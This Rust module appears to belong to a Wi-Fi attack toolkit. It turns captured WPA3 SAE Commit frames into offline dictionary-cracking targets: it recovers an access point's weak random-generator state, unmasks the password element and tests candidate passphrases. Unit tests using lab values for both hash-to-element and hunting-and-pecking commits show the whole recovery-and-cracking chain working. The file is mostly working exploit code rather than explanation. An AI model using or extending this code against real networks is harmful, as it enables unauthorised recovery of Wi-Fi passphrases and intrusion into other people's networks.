//! A recovered SAE Commit as a dictionary target: PT for hash-to-element, PWE.x
//! for hunting-and-pecking (baseline `crack/sae_recovery.py`).
//!
//! `recover_sae_capture` (the campaign/watcher entry point that builds a capture
//! from an `AccessPoint` commit) lives with those callers; this module holds the
//! pure capture-to-target and state-storage steps used by persistence and vault.

use wifit3_crypto::sae::{self, SaePoint};
use wifit3_crypto::state_search::{rand_and_mask, scalar_of};
use wifit3_protocol::mac::str_to_mac;
use wifit3_types::dot11::SaeCommitStatus;

use crate::sae_capture::SaeCapture;

/// A dictionary-cracking target derived from a recovered SAE Commit.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SaeTarget {
    pub method: SaeCommitStatus,
    pub ssid_bytes: Vec<u8>,
    pub mac_a: [u8; 6],
    pub mac_b: [u8; 6],
    pub pt: Option<SaePoint>,
    pub pwe_x: Option<Vec<u8>>,
}

fn same_integer(left: &[u8], right: &[u8]) -> bool {
    fn trimmed(bytes: &[u8]) -> &[u8] {
        let start = bytes.iter().position(|&byte| byte != 0).unwrap_or(bytes.len());
        &bytes[start..]
    }
    trimmed(left) == trimmed(right)
}

/// Fill `capture`'s recovery fields from a swept state; false when it fails the
/// scalar or the commit element is not a valid P-256 point.
pub fn store_recovered_state(capture: &mut SaeCapture, state: u32) -> bool {
    let (rand, mask) = rand_and_mask(state);
    if !same_integer(&scalar_of(&rand, &mask), &capture.scalar) {
        return false;
    }
    let element = SaePoint { x: capture.element_x.clone(), y: capture.element_y.clone() };
    let Some(pwe) = sae::pwe_from_commit(&mask, &element) else {
        return false;
    };
    capture.lfsr_state = Some(state.to_be_bytes().to_vec());
    capture.mask = Some(mask);
    capture.pwe_x = Some(pwe.x);
    capture.pwe_y = Some(pwe.y);
    true
}

/// `capture`'s dictionary target, or None until its PWE has been recovered.
pub fn sae_target(capture: &SaeCapture) -> Option<SaeTarget> {
    let pwe_x = capture.pwe_x.clone()?;
    let pwe_y = capture.pwe_y.clone()?;
    let ssid_bytes = capture.ssid_bytes.clone()?;
    let mac_a = str_to_mac(&capture.bssid).ok()?;
    let mac_b = str_to_mac(&capture.client_mac).ok()?;
    if capture.method == SaeCommitStatus::HuntAndPeck {
        return Some(SaeTarget {
            method: capture.method,
            ssid_bytes,
            mac_a,
            mac_b,
            pt: None,
            pwe_x: Some(pwe_x),
        });
    }
    let pt = sae::pt_from_pwe(&SaePoint { x: pwe_x, y: pwe_y }, &mac_a, &mac_b)?;
    Some(SaeTarget { method: capture.method, ssid_bytes, mac_a, mac_b, pt: Some(pt), pwe_x: None })
}

/// True when `passphrase` derives `target`. A hunting-and-pecking target without
/// its recovered PWE x never matches (the baseline raises `ValueError` there).
pub fn passphrase_matches(target: &SaeTarget, passphrase: &[u8]) -> bool {
    if target.method != SaeCommitStatus::HuntAndPeck {
        return match (&target.pt, sae::derive_pt(passphrase, &target.ssid_bytes)) {
            (Some(expected), Some(derived)) => *expected == derived,
            _ => false,
        };
    }
    let Some(pwe_x) = target.pwe_x.as_deref() else {
        return false;
    };
    sae::hunting_and_pecking_matches_x(passphrase, &target.mac_a, &target.mac_b, pwe_x)
}

#[cfg(test)]
mod tests {
    use super::*;

    const STATE: u32 = 0x1e1b_b039;
    const SSID: &[u8] = b"example";
    const PASSPHRASE: &[u8] = b"password";
    const BSSID: &str = "02:00:00:00:00:01";
    const CLIENT: &str = "02:00:00:00:00:02";

    const LAB_H2E: (u32, &str) =
        (0x1e1b_b039, "a8742c2e1c72dbc804fcfc9be4d0b2142328655540df38c88086ac84415442c9");
    const LAB_HUNTING: (u32, &str) =
        (0x0ea7_6737, "a7eba404c4f6efea88d4ce13ab8be9fe72d994daaaeb881d683a22ebcb45d2d7");

    fn mac_pair() -> ([u8; 6], [u8; 6]) {
        (str_to_mac(BSSID).expect("mac a"), str_to_mac(CLIENT).expect("mac b"))
    }

    fn commit_for(pwe: &SaePoint, state: u32, method: SaeCommitStatus) -> SaeCapture {
        let (rand, mask) = rand_and_mask(state);
        let scaled = sae::point_multiply(&mask, Some(pwe)).expect("scaled pwe");
        let element = sae::point_negate(&scaled).expect("negated element");
        SaeCapture {
            bssid: BSSID.to_string(),
            ssid: Some("example".to_string()),
            ssid_bytes: Some(SSID.to_vec()),
            client_mac: CLIENT.to_string(),
            method,
            group: 19,
            captured_at: 1_765_900_000,
            scalar: scalar_of(&rand, &mask),
            element_x: element.x,
            element_y: element.y,
            lfsr_state: None,
            mask: None,
            pwe_x: None,
            pwe_y: None,
        }
    }

    fn hash_to_element_capture() -> SaeCapture {
        let (mac_a, mac_b) = mac_pair();
        let pt = sae::derive_pt(PASSPHRASE, SSID).expect("pt");
        let pwe = sae::derive_pwe_from_pt(Some(&pt), &mac_a, &mac_b).expect("pwe");
        commit_for(&pwe, STATE, SaeCommitStatus::HashToElement)
    }

    fn hunting_capture() -> SaeCapture {
        let (mac_a, mac_b) = mac_pair();
        let pwe = sae::derive_pwe_hunting_and_pecking(PASSPHRASE, &mac_a, &mac_b).expect("pwe");
        commit_for(&pwe, STATE, SaeCommitStatus::HuntAndPeck)
    }

    #[test]
    fn the_lab_states_reproduce_their_capture_scalars() {
        for (state, scalar) in [LAB_H2E, LAB_HUNTING] {
            let (rand, mask) = rand_and_mask(state);
            let computed: String =
                scalar_of(&rand, &mask).iter().map(|byte| format!("{byte:02x}")).collect();
            assert_eq!(computed, scalar);
        }
    }

    #[test]
    fn a_hash_to_element_commit_recovers_its_pwe_and_cracks() {
        let mut capture = hash_to_element_capture();
        assert!(store_recovered_state(&mut capture, STATE));
        let target = sae_target(&capture).expect("target");
        assert!(passphrase_matches(&target, PASSPHRASE));
        assert!(!passphrase_matches(&target, b"wrong"));
    }

    #[test]
    fn a_hunting_and_pecking_commit_recovers_its_pwe_and_cracks() {
        let mut capture = hunting_capture();
        assert!(store_recovered_state(&mut capture, STATE));
        let target = sae_target(&capture).expect("target");
        assert!(passphrase_matches(&target, PASSPHRASE));
        assert!(!passphrase_matches(&target, b"wrong"));
    }

    #[test]
    fn a_public_key_commit_cracks_like_hash_to_element() {
        let (mac_a, mac_b) = mac_pair();
        let pt = sae::derive_pt(PASSPHRASE, SSID).expect("pt");
        let pwe = sae::derive_pwe_from_pt(Some(&pt), &mac_a, &mac_b).expect("pwe");
        let mut capture = commit_for(&pwe, STATE, SaeCommitStatus::HashToElementPublicKey);
        assert!(store_recovered_state(&mut capture, STATE));
        let target = sae_target(&capture).expect("target");
        assert!(passphrase_matches(&target, PASSPHRASE));
        assert!(!passphrase_matches(&target, b"wrong"));
    }

    #[test]
    fn the_recovered_pwe_is_the_aps_own_pwe() {
        let (mac_a, mac_b) = mac_pair();
        let mut capture = hunting_capture();
        assert!(store_recovered_state(&mut capture, STATE));
        let expected =
            sae::derive_pwe_hunting_and_pecking(PASSPHRASE, &mac_a, &mac_b).expect("pwe");
        assert_eq!(capture.pwe_x.as_ref(), Some(&expected.x));
        assert_eq!(capture.pwe_y.as_ref(), Some(&expected.y));
    }

    #[test]
    fn a_state_that_fails_the_scalar_is_rejected() {
        let mut capture = hash_to_element_capture();
        assert!(!store_recovered_state(&mut capture, STATE ^ 1));
        assert!(capture.mask.is_none());
        assert!(capture.pwe_x.is_none());
    }

    #[test]
    fn there_is_no_target_before_the_pwe_is_recovered() {
        assert!(sae_target(&hash_to_element_capture()).is_none());
    }

    #[test]
    fn a_hash_to_element_target_is_the_mac_independent_pt() {
        let mut capture = hash_to_element_capture();
        assert!(store_recovered_state(&mut capture, STATE));
        let target = sae_target(&capture).expect("target");
        assert_eq!(target.pt, sae::derive_pt(PASSPHRASE, SSID));
        assert!(target.pwe_x.is_none());
    }
}
